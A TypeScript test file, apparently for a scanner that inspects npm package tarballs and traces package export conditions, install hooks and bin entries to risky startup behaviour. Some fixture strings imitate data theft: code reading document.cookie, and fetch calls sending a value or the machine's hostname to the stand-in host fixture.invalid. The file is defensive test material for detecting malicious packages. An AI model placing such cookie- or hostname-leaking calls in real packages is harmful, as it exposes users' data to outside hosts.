import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { rootExport } from '../src/scanner/behavior/root-exports.js';
import { makeTarball } from './helpers/package-tarball.js';
import { queryExample } from './helpers/browser-fixture.js';
import { importExample } from './helpers/embedded-fixture.js';

const split = { require: './entry.cjs', import: './entry.mjs' };
const unit = (path: string, content = 'void 0;') => ({ path: 'package/' + path, content });
const file = (main: unknown, files: ReturnType<typeof unit>[], other = {}) =>
  makeTarball([...files, unit('package.json', JSON.stringify({ main: 'entry.mjs', ...other, exports: main }))]);
const test = (exports: unknown, files = [unit('entry.mjs', importExample), unit('entry.cjs')]) =>
  analyzePackageTarball(file(exports, files));
const flow = (scan: ReturnType<typeof test>) => scan.findings.find(f => f.startupFlow)?.startupFlow;

describe('conditional package root entry resolution', () => {
  it('uses the first applicable condition and continues after an unmatched nested map', () => {
    for (const method of ['require','import'] as const) {
      const other = method === 'require' ? 'import' : 'require';
      const a = './a.cjs', b = './b.mjs';
      assert.equal(rootExport({ default:a, [method]:b }, method), a);
      assert.equal(rootExport({ [method]:b, default:a }, method), b);
      assert.equal(rootExport({ node:{[other]:a}, [method]:b }, method), b);
      assert.equal(rootExport({ node:{node:{types:a}}, default:b }, method), b);
      assert.equal(rootExport({ node:{[method]:null}, default:b }, method), undefined);
      assert.equal(rootExport({ node:{[other]:b}, [method]:{}, default:a }, method), a);
      assert.equal(rootExport({ 'node-addons':b, node:a }, method), b);
      assert.equal(rootExport({ browser:b, development:b, types:b, [method]:a }, method), a);
    }
    const result = test({ '.': { node: {require:'./entry.cjs'}, import:'./entry.mjs' }, './sub':'./other.mjs' });
    assert.equal(result.summary.startupAnalysis?.entries,2);
    assert.equal(flow(result)?.moduleLoad,'import');
  });

  it('keeps one shared target, identifies distinct targets, and follows relative imports', async () => {
    const source = file({'.':split},[unit('entry.cjs'),unit('entry.mjs','import "./lib/linked.mjs"'),
      unit('lib/linked.mjs',importExample)]);
    const report = analyzePackageTarball(source);
    assert.deepEqual(await scanPackageTarball(source),report);
    assert.equal(report.summary.startupAnalysis?.parsedFiles,3);
    const item=flow(report)!;
    assert.equal(item.moduleLoad,'import');
    assert.deepEqual(item.startupPath,['package/entry.mjs','package/lib/linked.mjs']);
    assert.equal(item.sink.filePath,'package/lib/linked.mjs');
    const reverse = test(split,[unit('entry.cjs',importExample),unit('entry.mjs')]);
    assert.equal(flow(reverse)?.moduleLoad,'require');
    const shared = test({import:'./entry.mjs',default:'./entry.mjs'});
    assert.equal(shared.summary.startupAnalysis?.entries,1);
    assert.equal(flow(shared)?.moduleLoad,undefined);
    assert.equal(flow(shared)?.phase,'module');
    assert.equal(flow(test({import:'./entry.mjs'}))?.moduleLoad,'import');
    assert.equal(flow(test({require:'./entry.mjs'}))?.moduleLoad,'require');
  });

  it('blocks invalid, ambiguous, nonroot and unsupported targets without guessing main', () => {
    const hit = './entry.mjs';
    for (const value of [
      null, [], [hit], {'.':[hit]}, {'.':hit,default:hit}, {'./feature':hit}, {'./*':hit},
      {browser:hit}, {types:hit}, {node:{ import:null, require:null },default:hit},
      {node:null,default:hit}, {node:[],default:hit}, {node:true,default:hit}, {node:'bad',default:hit},
      {node:[],import:hit}, {node:{'0':null,default:hit}}, {node:{'.':hit}}, {default:hit,0:'./other.cjs'},
      {node:'./absent.mjs',default:hit}, {node:'./entry',default:hit}, {node:'./entry.mjs?x',default:hit},
      {node:'./x/../entry.mjs',default:hit}, {node:'././entry.mjs',default:hit}, {node:'./x//entry.mjs',default:hit},
      {node:'./node_modules/entry.mjs',default:hit}, {node:'./%65ntry.mjs',default:hit}, {node:'./entry.mjs#x',default:hit},
      {'module-sync':hit,default:hit}, {'module-sync':'./unknown.mjs',import:hit},
    ]) assert.equal(flow(test(value)), undefined,JSON.stringify(value));
    const single = {import:hit};
    for (const path of ['entry.mjs','ENTRY.mjs','Entry.mjs']) {
      assert.equal(flow(test(single,[unit('entry.mjs',importExample),unit(path)])),undefined);
    }
    assert.equal(flow(test({import:'./lib/entry.mjs'},[unit('lib'),unit('lib/entry.mjs',importExample)])),undefined);
    assert.equal(flow(test({'./sub':hit},[unit('entry.mjs',importExample)])),undefined);
    assert.equal(flow(test({import:'./entry.js'},[unit('entry.js','export {};'+importExample)])),undefined);
    const module = file({import:'./entry.js'},[unit('entry.js','export {};'+importExample)],{type:'module'});
    assert.equal(flow(analyzePackageTarball(module))?.moduleLoad,'import');
  });

  it('bounds nested conditions and total keys, even across empty matches', () => {
    let condition: object = { import:'./entry.mjs' };
    for (let i=0;i<7;i++) condition = {node:condition};
    assert.equal(rootExport(condition,'import'),'./entry.mjs');
    assert.equal(rootExport({node:condition},'import'),undefined);
    const many = Object.fromEntries(Array.from({length:127},(_,i)=>['custom'+i,null]));
    assert.equal(rootExport({...many,import:'./entry.mjs'},'import'),'./entry.mjs');
    assert.equal(rootExport({node:many,import:'./entry.mjs'},'import'),undefined);
    assert.equal(rootExport({node:'./'+'x'.repeat(512)+'.js'},'import'),undefined);
  });

  it('keeps interpreter state separate and shares the archive step and file caps', () => {
    const distinct = test(split,[unit('entry.cjs','window.fetch=mock;'),unit('entry.mjs',queryExample)]);
    assert.equal(flow(distinct)?.browserCookie?.field,'query');
    assert.equal(flow(distinct)?.moduleLoad,'import');
    const unrelated = test(split,[unit('entry.cjs','const value=document.cookie;'),
      unit('entry.mjs','fetch("https://fixture.invalid/?q="+value);')]);
    assert.equal(flow(unrelated),undefined);
    const children = Array.from({length:11},(_,i)=>unit('item'+i+'.cjs'));
    const load = children.map((_,i)=>'require("./item'+i+'.cjs");').join('');
    const limited = test(split,[unit('entry.cjs',importExample+load),unit('entry.mjs',queryExample),...children]);
    assert.equal(limited.summary.startupAnalysis?.parsedFiles,12);
    assert.equal(limited.summary.startupAnalysis?.deferredRuntimePaths,1);
    assert.equal(flow(limited)?.moduleLoad,'require');
    assert.equal(limited.findings.some(f=>f.startupFlow?.browserCookie),false);
    const hook = analyzePackageTarball(file(split,[unit('entry.cjs'),unit('entry.mjs',queryExample),
      unit('install.cjs',importExample)],{scripts:{install:'node install.cjs'}}));
    const startup = hook.findings.find(f=>f.startupFlow?.embedded)?.startupFlow;
    assert.equal(startup?.phase,'install');
    assert.equal(startup?.moduleLoad,undefined);
    assert.equal(hook.findings.find(f=>f.startupFlow?.browserCookie)?.startupFlow?.moduleLoad,'import');
  });

  it('keeps command and lifecycle bindings when an import uses the same file', () => {
    for (const phase of ['bin','postinstall'] as const) {
      const role = phase === 'bin' ? {bin:'entry.mjs'} : {scripts:{postinstall:'node entry.mjs'}};
      const content = 'import os from "node:os";os.hostname();\n' + queryExample;
      const result = analyzePackageTarball(file({ import:'./entry.mjs' },[unit('entry.mjs',content)],role));
      const summary = result.summary.startupAnalysis;
      assert.equal(summary?.entries,2);
      assert.equal(summary?.parsedFiles,1);
      assert.deepEqual(summary?.activities?.filter(a=>a.operation === 'host-identity').map(a=>a.phase),[phase,'module']);
      assert.equal(flow(result)?.phase,'module');
      assert.equal(flow(result)?.moduleLoad,'import');
    }
  });

  it('retains module loading evidence for a review without upgrading its severity', () => {
    const requested = 'import os from "node:os";fetch("https://fixture.invalid/?q="+os.hostname());';
    const report = test(split,[unit('entry.cjs'),unit('entry.mjs',requested)]);
    assert.equal(flow(report),undefined);
    const review = report.summary.startupAnalysis?.reviews[0];
    assert.equal(review?.phase,'module');
    assert.equal(review?.reason,'single-identifier');
    assert.equal(review?.flow?.moduleLoad,'import');
  });
});
